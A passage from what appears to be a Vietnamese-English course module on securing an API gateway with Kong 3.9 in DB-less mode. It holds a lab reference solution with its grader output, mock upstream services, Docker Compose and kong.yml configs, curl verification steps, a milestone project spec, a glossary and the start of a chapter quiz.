    body: JSON.stringify({
      services: { 'equipment-svc': &#96;http://127.0.0.1:&#36;{PORT_EQUIPMENT}&#96; },
      routes: [{ name: 'bad-route', prefix: '/api/ghost', service: 'missing-svc', stripPath: true }],
    }),
  });
  const rAfterBad = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;, {
    headers: { 'x-api-key': 'key-pro-01' },
  });
  check(
    'C10',
    1,
    'Broken POST /config rejected (400) &amp; live routes survive (200)',
    rBadCfg.status === 400 &amp;&amp; rAfterBad.status === 200,
    &#96;reload=HTTP &#36;{rBadCfg.status}, liveRouteAfter=HTTP &#36;{rAfterBad.status}&#96;
  );

  const earned = results.reduce((sum, r) =&gt; sum + (r.passed ? r.pts : 0), 0);
  console.log(&#96;&#92;n=== LAB 0 REFERENCE SCORE: &#36;{earned}/10 (READY FOR MILESTONE 0) ===&#96;);
  process.exitCode = earned === 10 ? 0 : 1;
}

const safetyTimer = setTimeout(() =&gt; {
  console.error('Safety timeout hit — exiting.');
  process.exit(1);
}, 10000);
safetyTimer.unref();

try {
  await Promise.all([
    listen(equipmentService, PORT_EQUIPMENT),
    listen(lockersService, PORT_LOCKERS),
    listen(proxyServer, PORT_PROXY),
    listen(adminServer, PORT_ADMIN),
  ]);
  await runGrader();
} finally {
  clearTimeout(safetyTimer);
  await Promise.all([
    close(proxyServer),
    close(adminServer),
    close(equipmentService),
    close(lockersService),
  ]);
}</code></pre>

<p>Output thật đo được khi chạy <code>node chay/api-gateway-0-3-lab/02-reference-solution.mjs</code> (trên máy soạn: macOS arm64, Node v22.23.3 — một lần chạy, mã thoát <code>0</code>; thời gian ms trên máy bạn sẽ khác):</p>
<div class="out">[GW-ACCESS] gw-001 GET /healthz -&gt; healthz 200 (0.0ms)
[PASS] (1/1) C1 Proxy /healthz smoke-test -&gt; HTTP 200
[GW-ACCESS] gw-002 GET /api/equipment/items -&gt; equipment-svc/items 200 (2.2ms)
[PASS] (1/1) C2 Route /api/equipment/items strips prefix to /items -&gt; HTTP 200, path=/items
[GW-ACCESS] gw-003 GET /api/lockers/available -&gt; key-auth 401 (0.0ms)
[PASS] (1/1) C3 Missing API key blocked at door (401) -&gt; HTTP 401
[GW-ACCESS] gw-004 GET /api/lockers/available -&gt; lockers-svc/available 200 (1.3ms)
[GW-ACCESS] gw-005 GET /api/lockers/available -&gt; rate-limit:student-free 429 (0.0ms)
[PASS] (1/1) C4 Free consumer exceeds limit=2 -&gt; 429 + Retry-After -&gt; HTTP 429, Retry-After=60
[GW-ACCESS] gw-006 GET /api/lockers/available -&gt; lockers-svc/available 200 (1.5ms)
[PASS] (1/1) C5 Spoofed x-consumer-id overwritten to real consumer -&gt; HTTP 200, consumer=club-pro
[PASS] (1/1) C6 Direct bypass to lockers-spring blocked (403) -&gt; HTTP 403
[PASS] (1/1) C7 Gateway returns X-Request-Id header -&gt; X-Request-Id=gw-006
[PASS] (1/1) C8 Admin API rejects call without admin token (403) -&gt; HTTP 403
[PASS] (1/1) C9 DB-less Admin API blocks incremental POST /routes (405) -&gt; HTTP 405
[GW-ACCESS] gw-007 GET /api/lockers/available -&gt; lockers-svc/available 200 (0.7ms)
[PASS] (1/1) C10 Broken POST /config rejected (400) &amp; live routes survive (200) -&gt; reload=HTTP 400, liveRouteAfter=HTTP 200

=== LAB 0 REFERENCE SCORE: 10/10 (READY FOR MILESTONE 0) ===</div>

<p><strong>Bản Kong OSS <code>kong:3.9</code> DB-less tương đương (chạy bằng Docker trên máy bạn):</strong> <em>(đoạn này chưa chạy trên máy soạn — cần Docker trên máy bạn; hành vi tương đương đã chạy thật ở gateway Node tham khảo phía trên)</em>. Chú ý lý do ta đưa hai service giả lập chạy liên tục vào ngay trong Docker Compose thay vì trỏ Kong vào <code>02-reference-solution.mjs</code> ngoài máy thật: tệp chấm điểm đóng server ngay sau khi chấm xong và chỉ nghe trên <code>127.0.0.1</code> (trên Linux, container không gọi được tới địa chỉ này qua <code>host.docker.internal</code>), nên Kong sẽ trả <code>502 Bad Gateway</code>. Đặt hai service giả lập cùng Compose giúp Kong gọi thẳng theo tên service (<code>http://equipment-svc:3001</code> và <code>http://lockers-svc:3002</code>) đồng nhất trên cả Linux, macOS lẫn Windows mà không mở cổng backend ra máy thật. (<strong>Cảnh báo mở cổng:</strong> nghe <code>0.0.0.0</code> bên trong container Compose không khai báo <code>ports:</code> là an toàn vì chỉ nằm trong mạng riêng của Docker; nếu bạn chạy <code>03-mock-upstreams.mjs</code> trực tiếp trên máy thật thay vì trong Compose, đừng để <code>0.0.0.0</code> trên mạng LAN dùng chung khi chưa có tường lửa.)</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-3-lab/03-mock-upstreams.mjs</span>
<span class="tok-comment">// Service gia lap chay lien tuc trong Docker Compose (khong cong bo cong ra may that).</span>
import http from 'node:http';

const INTERNAL_SECRET = 'hub-internal-secret-ch0';
const mode = process.argv[2] ?? 'equipment';
const config =
  mode === 'lockers'
    ? { port: 3002, name: 'lockers-spring', path: '/available', key: 'lockers', data: ['B1-04', 'B1-09'] }
    : { port: 3001, name: 'equipment-node', path: '/items', key: 'items', data: ['Oscilloscope-01', 'RaspberryPi-5'] };

const host = process.env.BIND_HOST ?? '0.0.0.0';
const port = Number(process.env.PORT ?? config.port);

http
  .createServer((req, res) =&gt; {
    if (req.headers['x-internal-gateway-secret'] !== INTERNAL_SECRET) {
      res.writeHead(403, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ service: config.name, error: 'Forbidden: direct bypass blocked' }));
      return;
    }
    if (req.url === config.path) {
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(
        JSON.stringify({
          service: config.name,
          path: req.url,
          <span class="tok-comment">// Kong key-auth dat ten consumer o X-Consumer-Username (con X-Consumer-ID la UUID noi bo)</span>
          consumer: req.headers['x-consumer-username'] ?? req.headers['x-consumer-id'] ?? 'anonymous',
          requestId: req.headers['x-request-id'] ?? 'none',
          [config.key]: config.data,
        })
      );
      return;
    }
    res.writeHead(404, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ service: config.name, error: 'Not found', path: req.url }));
  })
  .listen(port, host, () =&gt; {
    console.log(&#96;&#36;{config.name} listening on http://&#36;{host}:&#36;{port}&#96;);
  });</code></pre>

<pre><code class="language-yaml"><span class="tok-comment"># docker-compose.yml — Kong OSS 3.9 DB-less + 2 service noi bo (chua chay tren may soan — can Docker)</span>
services:
  equipment-svc:
    image: node:22-alpine
    working_dir: /app
    command: ["node", "03-mock-upstreams.mjs", "equipment"]
    volumes:
      - ./03-mock-upstreams.mjs:/app/03-mock-upstreams.mjs:ro

  lockers-svc:
    image: node:22-alpine
    working_dir: /app
    command: ["node", "03-mock-upstreams.mjs", "lockers"]
    volumes:
      - ./03-mock-upstreams.mjs:/app/03-mock-upstreams.mjs:ro

  kong:
    image: kong:3.9
    depends_on:
      - equipment-svc
      - lockers-svc
    environment:
      KONG_DATABASE: "off"
      KONG_DECLARATIVE_CONFIG: /kong/declarative/kong.yml
      KONG_PROXY_ACCESS_LOG: /dev/stdout
      KONG_PROXY_ERROR_LOG: /dev/stderr
      KONG_ADMIN_LISTEN: 0.0.0.0:8001
    volumes:
      - ./kong.yml:/kong/declarative/kong.yml:ro
    ports:
      - "8000:8000"
      - "127.0.0.1:8001:8001"</code></pre>

<pre><code class="language-yaml"><span class="tok-comment"># kong.yml — Cau hinh khai bao cho Kong 3.9 OSS (chua chay tren may soan — can Docker)</span>
_format_version: "3.0"

services:
  - name: equipment-svc
    url: http://equipment-svc:3001
    routes:
      - name: equipment-route
        paths:
          - /api/equipment
        strip_path: true
    plugins:
      - name: key-auth
        config:
          key_names:
            - x-api-key

  - name: lockers-svc
    url: http://lockers-svc:3002
    routes:
      - name: lockers-route
        paths:
          - /api/lockers
        strip_path: true
    plugins:
      - name: key-auth
        config:
          key_names:
            - x-api-key

routes:
  - name: healthz-route
    paths:
      - /healthz
    strip_path: false
    plugins:
      - name: request-termination
        config:
          status_code: 200
          content_type: application/json
          body: '{"status":"ok","mode":"db-less"}'

consumers:
  - username: student-free
    keyauth_credentials:
      - key: key-free-01
    plugins:
      - name: rate-limiting
        config:
          minute: 2
          policy: local

  - username: club-pro
    keyauth_credentials:
      - key: key-pro-01
    plugins:
      - name: rate-limiting
        config:
          minute: 5
          policy: local

plugins:
  - name: request-transformer
    config:
      replace:
        headers:
          - x-internal-gateway-secret:hub-internal-secret-ch0
      add:
        headers:
          - x-internal-gateway-secret:hub-internal-secret-ch0
  - name: correlation-id
    config:
      header_name: X-Request-Id
      echo_downstream: true</code></pre>

<p><strong>Hai chi tiết rất dễ trượt trong <code>kong.yml</code> phía trên:</strong> thứ nhất, trong plugin <code>request-transformer</code> ta phải khai báo CẢ <code>replace.headers</code> lẫn <code>add.headers</code> với cùng chuỗi bí mật — vì <code>replace</code> chỉ thay giá trị khi header đó đã có sẵn trong request (chặn trường hợp client cố tình gửi giả), chứ KHÔNG tự thêm header mới; còn <code>add</code> sẽ chèn <code>x-internal-gateway-secret</code> cho mọi request bình thường vốn không mang header này, nếu thiếu service phía sau sẽ trả <code>403</code>. Thứ hai, <code>key-auth</code> được gắn riêng lên <code>equipment-svc</code> và <code>lockers-svc</code> thay vì bật toàn cục, nhờ đó route <code>/healthz</code> khai báo bằng plugin mã nguồn mở <code>request-termination</code> vẫn trả <code>200 OK</code> không cần API key, trong khi các route nghiệp vụ vẫn chặn <code>401</code> nếu thiếu key.</p>

<p>Sau khi chạy <code>docker compose up</code> trên máy mình, bạn kiểm tra lại bằng bộ lệnh sau <em>(chưa chạy trên máy soạn — cần Docker và công cụ decK)</em>:</p>
<pre><code class="language-bash"><span class="tok-comment"># 1. Kiem tra cu phap YAML truoc khi nap (can decK CLI)</span>
deck file validate kong.yml

<span class="tok-comment"># 2. Route /healthz da khai bao (request-termination) -&gt; ky vong HTTP 200 OK</span>
curl -i http://127.0.0.1:8000/healthz

<span class="tok-comment"># 3. Goi thieu API key vao route co bao ve -&gt; ky vong nhan HTTP 401 Unauthorized</span>
curl -i http://127.0.0.1:8000/api/lockers/available

<span class="tok-comment"># 4. Dung key goi Free -&gt; 2 luot dau 200, luot 3 nhan 429 + Retry-After + header RateLimit-*</span>
KEY_FREE_01=key-free-01
curl -i -H "x-api-key: &#36;KEY_FREE_01" http://127.0.0.1:8000/api/equipment/items
curl -i -H "x-api-key: &#36;KEY_FREE_01" http://127.0.0.1:8000/api/lockers/available
curl -i -H "x-api-key: &#36;KEY_FREE_01" http://127.0.0.1:8000/api/lockers/available

<span class="tok-comment"># 5. Xac nhan Admin API che do DB-less chan ghi le -&gt; ky vong HTTP 405</span>
curl -i -X POST http://127.0.0.1:8001/routes -d "name=rogue" -d "paths[]=/rogue"</code></pre>
<p>Khi chạy đúng năm bước trên máy của bạn, Kong sẽ trả <code>200 OK</code> ở <code>/healthz</code>, trả <code>401</code> khi thiếu key trên route nghiệp vụ, trả <code>200 OK</code> kèm các header <code>RateLimit-Limit</code>, <code>RateLimit-Remaining</code>, <code>RateLimit-Reset</code> và <code>X-Request-Id</code> ở hai lượt có key đầu tiên, trả <code>429 Too Many Requests</code> kèm <code>Retry-After</code> ở lượt thứ ba, và trả <code>405 Method Not Allowed</code> khi thử ghi lẻ qua Admin API. <strong>Hai điểm khác nhau giữa bản Node và Kong thật bạn cần nhớ:</strong> (1) <em>Cách căn cửa sổ rate limit:</em> bản Node mở cửa sổ 60 giây tính từ request đầu tiên (nên <code>Retry-After</code> xấp xỉ 60), còn plugin <code>rate-limiting</code> của Kong lại đếm theo từng phút đồng hồ (ví dụ <code>14:05:00–14:05:59</code>); vì vậy <code>Retry-After</code> do Kong trả thường nhỏ hơn 60 giây, và nếu ba lệnh <code>curl</code> của bạn vắt qua ranh giới chuyển phút thì lượt 3 vẫn trả <code>200 OK</code> — gặp trường hợp đó bạn chỉ cần chạy lại nhanh cả ba lượt trong cùng một phút. (2) <em>Header định danh consumer:</em> trong bản Node bạn vừa làm ta gán <code>x-consumer-id: club-pro</code>, còn trên Kong thật <code>key-auth</code> đặt <code>X-Consumer-ID</code> là mã UUID nội bộ của Kong, trong khi tên dễ đọc <code>club-pro</code> nằm ở header <code>X-Consumer-Username</code> (đồng thời ghi đè mọi bản trùng giả mạo do client gửi) — đó là lý do <code>03-mock-upstreams.mjs</code> đọc <code>x-consumer-username</code> trước. Sang <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-2-1-key-auth">Bài 2.1</a> và <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-2-2-jwt">Bài 2.2</a> bạn sẽ đào sâu khâu xác thực và tin cậy header.</p>

<h3>🚀 Thử thách thêm (cho người muốn đào sâu)</h3>
<ul>
  <li><strong>Thử thách A — Cân bằng tải mini có dự phòng ngay sau gateway:</strong> dựng thêm bản sao thứ hai của <code>equipment-node</code> ở cổng <code>21444</code>, cho bản sao 1 cố tình trả <code>503</code> ở mỗi lượt thứ 3, rồi thêm chia tải xoay vòng (round-robin) + chuyển dự phòng trong <code>proxyServer</code> để client vẫn nhận <code>200 OK</code> (mở đường cho <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-2-upstream-lb">Bài 1.2</a>).</li>
  <li><strong>Thử thách B — Xem trước khác biệt (dry-run diff) trước khi gọi <code>POST /config</code>:</strong> thêm nhánh <code>POST /config?dry_run=1</code> trong <code>adminServer</code> để so <code>liveConfig.routes</code> với <code>candidate.routes</code> và in ra route nào <code>+ thêm</code> / <code>- xoá</code> mà chưa nạp thật — mô phỏng đúng lệnh <code>deck gateway diff</code>.</li>
  <li><strong>Thử thách C — Thử chế độ Postgres trên Docker máy bạn:</strong> chuyển stack Compose sang chế độ Postgres (từ <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-2-cai-dat">Bài 0.2</a>), tạo thêm một route qua Admin API, khởi động lại bằng <code>docker compose restart kong</code> rồi kiểm chứng route vẫn còn nguyên sau khi bật lại.</li>
</ul>

<h3>🛠 Mốc dự án 0 — Khởi tạo cổng vào cho đề tài xuyên suốt</h3>
<p>Bây giờ hãy mang trọn bộ kiến thức Chương 0 lắp vào <strong>đề tài dự án xuyên suốt</strong> bạn đã đăng ký ở <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-8-bat-dau-tai-day">Bài 0.8</a>. Từ Chương 1 tới Chương 8, mỗi mốc sẽ lắp thêm một lớp năng lực vào đúng kho mã này cho tới <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-9-2-capstone">Dự án cuối 9.2</a>.</p>

<p class="note-ct"><strong>Lưu ý riêng cho dự án LabFlow AI của bạn:</strong> với đề tài <strong>Cổng vào LabFlow</strong> (gateway đứng trước service phòng lab Node.js + service đặt lịch Spring Boot + service thông báo), Mốc 0 cố tình chỉ nêu yêu cầu, cấu trúc thư mục, tiêu chí đạt và gợi ý thiết kế — KHÔNG viết sẵn lời giải trọn gói — để từng quyết định kiến trúc thật sự là của bạn và bạn bảo vệ được trong buổi phỏng vấn thực tập/backend.</p>

<table>
  <thead>
    <tr><th>Đề tài xuyên suốt (từ Bài 0.8)</th><th>Phần bạn dựng ở Mốc dự án 0</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Mặc định — Cổng vào LabFlow</strong></td><td>Khung repo + tệp ADR giải thích vì sao 3 service (phòng lab Node.js, đặt lịch Spring Boot, thông báo) cần Kong; Compose <code>kong:3.9</code> DB-less khoá <code>127.0.0.1:8001:8001</code> + 2 route đầu tiên (<code>/api/labs</code>, <code>/api/bookings</code>) + script smoke-test.</td></tr>
    <tr><td><strong>Biến thể 1 — API Thời tiết / Tỉ giá theo gói</strong></td><td>ADR giải thích vì sao bán API gói Free/Pro cần gateway; Compose DB-less + service giả lập + route <code>/api/v1/weather</code> + smoke-test kiểm <code>200</code>/<code>404</code>.</td></tr>
    <tr><td><strong>Biến thể 2 — Đặt vé sự kiện / homestay</strong></td><td>ADR lý giải một cửa vào cho Catalog, Booking và Payment giả lập; Compose DB-less khoá Admin API + 2 tiền tố route đầu tiên + smoke-test.</td></tr>
    <tr><td><strong>Biến thể 3 — Cổng BFF nền tảng học trực tuyến</strong></td><td>ADR nêu lý do tách lưu lượng Web/Mobile cần gateway và BFF về sau; Compose DB-less + 2 route giả lập <code>/api/courses</code>, <code>/api/progress</code> + smoke-test.</td></tr>
    <tr><td><strong>Biến thể 4 — Cổng thương mại điện tử mini</strong></td><td>ADR cho 3 service Product, Cart, Order không mở cổng công khai; Compose DB-less + 2 tiền tố route + phép thử khoá cửa sau.</td></tr>
    <tr><td><strong>Biến thể 5 — Đề tài tự chọn (đồ án / cá nhân)</strong></td><td>Áp đúng 4 đầu ra tương đương lên 2–3 service backend của riêng bạn (nếu mục nào cần điều chỉnh thì ghi rõ trong <code>README.md</code>).</td></tr>
  </tbody>
</table>

<p><strong>Cấu trúc thư mục gợi ý cho kho mã Mốc dự án 0:</strong></p>
<pre><code class="language-text">my-api-gateway-project/
├── README.md                     # Ten de tai, 2-3 service, cong va cach chay
├── NOTES.md                      # 2 cau tong ket moi chuong (hoan thanh Chuong 0!)
├── docker-compose.yml            # kong:3.9 DB-less (8000:8000, 127.0.0.1:8001:8001) + service gia lap noi bo (khong mo cong may that)
├── services/
│   └── stub-upstreams.mjs        # 2 service gia lap toi gian chay trong Compose (kiem tra secret noi bo)
├── gateway/
│   └── kong.yml                  # _format_version: "3.0", route /healthz (request-termination) + 2 service/route + key-auth
├── docs/
│   └── adr-00-why-gateway.md     # 1) Vi sao gateway KHONG thua o he thong nay
│                                 # 2) So do 4 tang (Proxy / LB / Gateway / Mesh)
│                                 # 3) Chon DB-less hay Postgres &amp; quy tac quay lui
└── scripts/
    └── smoke-test.mjs            # Goi /healthz da khai bao + 2 route GET KEM x-api-key; fail neu 401/404/502</code></pre>

<div class="callout ok">
  <p><strong>🎯 Mốc dự án 0 — Đạt khi:</strong></p>
  <ul>
    <li>Kho Git của bạn có commit/tag sạch <code>milestone-0</code> chứa đủ 7 tệp: <code>README.md</code>, <code>docs/adr-00-why-gateway.md</code>, <code>docker-compose.yml</code>, <code>services/stub-upstreams.mjs</code>, <code>gateway/kong.yml</code>, <code>scripts/smoke-test.mjs</code> và <code>NOTES.md</code>.</li>
    <li><code>docs/adr-00-why-gateway.md</code> trả lời rõ 3 ý: (1) vì sao Nginx thuần không còn đủ khi bạn tách 2–3 service, (2) vì sao chọn chế độ DB-less ở Mốc 0, và (3) cách giữ cổng Admin API <code>8001</code> không bao giờ lộ ra Internet.</li>
    <li><code>NOTES.md</code> đã ghi đủ hai câu chốt Chương 0: <em>API Gateway giải bài toán gì</em>, và <em>cấu hình sai thì hỏng gì</em>.</li>
    <li><code>gateway/kong.yml</code> khai báo một route <code>/healthz</code> thật (ví dụ gắn plugin mã nguồn mở <code>request-termination</code> trả <code>200</code>) và trỏ 2 service tới đúng tên service giả lập trong <code>docker-compose.yml</code> (với <code>key-auth</code> gắn trên các service nghiệp vụ để <code>/healthz</code> vẫn gọi được còn route nghiệp vụ bắt buộc có <code>x-api-key</code>).</li>
    <li>Trên máy có Docker của bạn, <code>docker compose up</code> bật sạch cả Kong lẫn service giả lập, script <code>smoke-test.mjs</code> gọi <code>/healthz</code> cùng 2 route GET cốt lõi <strong>có kèm header <code>x-api-key</code> hợp lệ</strong> và thoát mã <code>0</code> với <code>200 OK</code> qua cổng <code>8000</code>, đồng thời lệnh <code>curl -X POST http://127.0.0.1:8001/routes</code> trả về <code>405</code>.</li>
  </ul>
</div>

<p><strong>Bước tiếp theo của khoá:</strong> trước khi bước vào chia đường chuyên sâu ở <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-1-service-route">Bài 1.1</a> và GitOps với decK ở <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-3-khai-bao">Bài 1.3</a>, hãy tự kiểm tra phản xạ với <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-4-quiz">Bài kiểm tra Chương 0 (0.4 — 8 câu)</a>.</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Chạy nguyên bản <code>node chay/api-gateway-0-3-lab/01-starter-gateway.mjs</code> khi chưa sửa gì. Xác nhận màn hình in <code>LAB 0 STARTER SCORE: 1/10</code> (và thoát mã <code>1</code>) rồi tự giải thích vì sao <code>C5</code> in ra <code>consumer=admin-spoofed</code> còn <code>C10</code> làm <code>liveRouteAfter</code> rơi thành <code>HTTP 404</code>.</li>
<li>Lần lượt sửa từng lỗi một trên bản sao của <code>01-starter-gateway.mjs</code> (bắt đầu từ <code>stripPath</code>, sang <code>x-api-key</code> + đếm lượt, tới <code>INTERNAL_SECRET</code> + ghi đè header, rồi <code>ADMIN_TOKEN</code> + <code>405</code> + <code>validateDeclarativeConfig</code>) và chạy lại sau mỗi bước để nhìn từng dòng <code>[FAIL]</code> đổi sang <code>[PASS]</code>.</li>
<li>Chạy <code>node chay/api-gateway-0-3-lab/02-reference-solution.mjs</code> để đối chiếu cách viết và đọc kỹ từng dòng log <code>[GW-ACCESS]</code>.</li>
<li>Khởi tạo thư mục kho mã Mốc dự án 0 với đủ 7 tệp — <code>README.md</code>, <code>docs/adr-00-why-gateway.md</code>, <code>NOTES.md</code>, <code>docker-compose.yml</code>, <code>services/stub-upstreams.mjs</code>, <code>gateway/kong.yml</code> (khoá Admin API về <code>127.0.0.1:8001:8001</code> và khai báo <code>/healthz</code>), và <code>scripts/smoke-test.mjs</code> (gửi kèm <code>x-api-key</code> cho 2 route GET có bảo vệ) — rồi gắn tag <code>milestone-0</code>.</li>
</ol>
<p><strong>Đạt khi:</strong> tệp Node bạn tự sửa chạy in đủ <code>10/10</code> không còn dòng <code>[FAIL]</code> nào và thoát mã <code>0</code>, đồng thời kho mã Mốc 0 có đủ 7 tệp kể trên kèm 2 câu tổng kết Chương 0 trong <code>NOTES.md</code>.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Declarative config (cấu hình khai báo DB-less)</span><span class="v">Một tệp YAML duy nhất (<code>_format_version: "3.0"</code>) lưu trong Git mô tả toàn bộ service, route, consumer và plugin của Kong mà không cần cơ sở dữ liệu.</span></div>
  <div class="kv"><span class="k">Atomic reload (nạp cấu hình nguyên tử)</span><span class="v">Kiểm tra hợp lệ toàn bộ tệp cấu hình mới trước khi tráo bảng route đang chạy, để tệp lỗi bị từ chối bằng <code>400</code> mà lưu lượng thật vẫn trả <code>200 OK</code>.</span></div>
  <div class="kv"><span class="k">strip_path (cắt tiền tố đường dẫn)</span><span class="v">Tuỳ chọn trên route giúp bỏ phần đầu đã khớp ở gateway (như <code>/api/equipment</code>) rồi chỉ gửi phần còn lại (<code>/items</code>) xuống service phía sau.</span></div>
  <div class="kv"><span class="k">Header spoofing (giả mạo header danh tính)</span><span class="v">Kẻ tấn công tự chèn header tin cậy như <code>x-consumer-id: admin</code>; phòng bằng cách gateway luôn xoá và ghi đè lại từ danh tính đã xác thực.</span></div>
  <div class="kv"><span class="k">Direct bypass (đi vòng bỏ qua cổng)</span><span class="v">Gọi thẳng vào cổng của service nội bộ để né xác thực và rate limit ở gateway; chặn bằng mạng nội bộ riêng kết hợp xác thực chặng trong.</span></div>
  <div class="kv"><span class="k">Smoke-test (kiểm tra khói sau triển khai)</span><span class="v">Phép kiểm nhanh gọi đường sức khoẻ và các route GET cốt lõi ngay sau khi nạp cấu hình để bắt lập tức lỗi thiếu route (<code>404</code>) hoặc sập backend (<code>502</code>).</span></div>
  <div class="kv"><span class="k">ADR — Architecture Decision Record (ghi chép quyết định kiến trúc)</span><span class="v">Tài liệu Markdown ngắn ghi lại vì sao đội chọn một kiến trúc (như Kong DB-less) và chấp nhận đánh đổi nào.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>Một API Gateway đạt chuẩn không chỉ chuyển tiếp HTTP: nó làm trọn bộ cắt tiền tố route, kiểm vé ở cửa, giới hạn lượt gọi theo consumer, ghi đè header chống giả mạo, khoá cửa sau và gắn mã lần vết log trong một chỗ duy nhất.</li>
  <li>Tuyệt đối không tin header danh tính từ client như <code>x-consumer-id</code> — luôn ghi đè từ consumer đã xác thực và khoá chặt cổng service nội bộ chống đi vòng.</li>
  <li>Ở chế độ Kong 3.9 DB-less, Admin API từ chối ghi lẻ (<code>405</code>) và chỉ nạp nguyên khối qua <code>POST /config</code> — luôn kiểm hợp lệ trước khi tráo để tệp lỗi không xoá sạch tuyến đang sống.</li>
  <li>Luôn khoá Admin API về <code>127.0.0.1:8001:8001</code> trên máy thật và tránh viết <code>localhost</code> trong <code>kong.yml</code> chạy Docker (hãy dùng tên service Compose hoặc <code>host.docker.internal</code>).</li>
  <li>Mốc dự án 0 chốt sẵn kho Git, tệp ADR, khung Docker Compose DB-less và script smoke-test để mọi chương từ Chương 1 tới Dự án cuối 9.2 lắp nối trơn tru trên cùng một sản phẩm thật.</li>
</ul>

<a class="link-card" href="https://developer.konghq.com/gateway/db-less-mode/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Kong Gateway — DB-less and Declarative Configuration</span><span class="lc-sub">Tài liệu chính thức về chế độ KONG_DATABASE=off, cấu trúc tệp YAML khai báo và hành vi chỉ đọc của Admin API.</span></span>
</a>
<a class="link-card" href="https://developer.konghq.com/deck/" target="_blank" rel="noopener">
  <span class="lc-ico">🛠️</span>
  <span class="lc-body"><span class="lc-title">decK — Declarative Configuration CLI for Kong</span><span class="lc-sub">Tài liệu chính thức cho bộ lệnh deck file validate, diff, sync và dump trong quy trình GitOps.</span></span>
</a>
<a class="link-card" href="https://datatracker.ietf.org/doc/html/rfc6585" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">RFC 6585 — Additional HTTP Status Codes (429 Too Many Requests)</span><span class="lc-sub">Chuẩn chính thức của IETF định nghĩa mã 429 và header Retry-After dùng trong phép kiểm C4.</span></span>
</a>
<a class="link-card" href="https://api-security.owasp.org/editions/2023/en/0x11-t10" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP API Security Top 10 (2023)</span><span class="lc-sub">Danh mục rủi ro bảo mật API chuẩn mực gồm xác thực yếu, tiêu thụ tài nguyên không giới hạn và sai cấu hình bảo mật.</span></span>
</a>
<a class="link-card" href="https://engineering.fb.com/2021/10/05/networking-traffic/outage-details/" target="_blank" rel="noopener">
  <span class="lc-ico">📰</span>
  <span class="lc-body"><span class="lc-title">Meta Engineering — More details about the October 4 outage (2021)</span><span class="lc-sub">Bài hậu kiểm chính thức của Meta về sự cố thay đổi cấu hình mạng lọt qua công cụ kiểm tự động làm mất toàn hệ thống.</span></span>
</a>
</div>
`,
    },
    {
      title: "0.4 — Chapter 0 quiz|||0.4 — Kiểm tra Chương 0",
      slug: "api-gateway-0-4-quiz",
      type: "QUIZ",
      isFreePreview: true,
      description: "Tám câu tình huống tổng hợp Chương 0: vai trò API Gateway, khi nào không nên lắp, phân biệt bốn tầng mạng, chế độ DB-less của Kong 3.9, khoá Admin API và chống giả mạo header.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 0 · Quiz</span>
<h2>Chapter 0 quiz: eight real scenarios before deep-diving into routing</h2>
<p class="lead">Eight scenario-based questions covering every lesson in Chapter 0, ordered from why an API gateway exists to running Kong 3.9 in DB-less mode and securing the front door. Time limit: 12 minutes — answer from understanding rather than guessing buzzwords.</p>

<div class="callout ok"><p>Aim for <strong>7/8</strong> before moving to <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-1-service-route">Lesson 1.1 — Services and routes</a>. The two concepts interviewers and production incidents punish hardest: knowing when <em>not</em> to install a gateway on a small monolith, and never leaving internal service ports or Kong Admin API (<code>:8001</code>) exposed to the public internet.</p></div>

<h3>Self-check before you start</h3>
<p>Tick these six items honestly before starting the timer. If any line feels shaky, open the linked lesson for two minutes first:</p>
<ul>
  <li>I can explain an API Gateway (front desk) in plain words, why business logic does not belong inside it, and how an unblocked backend port bypasses every gateway rule (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-8-bat-dau-tai-day">Lesson 0.8</a>).</li>
  <li>I can decide when a small monolith should stay on plain Nginx instead of adding Kong, and why every canary release needs written rollback numbers before switching traffic (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-9-bat-dau-khi-nao-can">Lesson 0.9</a>).</li>
  <li>I can place Reverse Proxy, Load Balancer, API Gateway, and Service Mesh (Istio/Linkerd) on one North–South vs. East–West map, and explain where plain Nginx hits its limit behind a shared NAT IP (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-1-so-sanh">Lesson 0.1</a>).</li>
  <li>I can choose between Kong 3.9 DB-less (<code>KONG_DATABASE=off</code>, <code>_format_version: "3.0"</code>) and Postgres mode, and predict what happens when a broken config hits <code>POST /config</code> (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-2-cai-dat">Lesson 0.2</a>).</li>
  <li>I can spot the Docker <code>localhost</code> 502 trap, bind Admin API safely to <code>127.0.0.1:8001:8001</code>, and follow the <code>decK</code> <code>validate</code> → <code>diff</code> → <code>sync</code> habit (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-2-cai-dat">Lesson 0.2</a>).</li>
  <li>I can strip untrusted identity headers like <code>x-consumer-id</code> from external clients and overwrite them from the verified consumer before forwarding to internal services (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-3-lab">Lesson 0.3 Lab</a>).</li>
</ul>

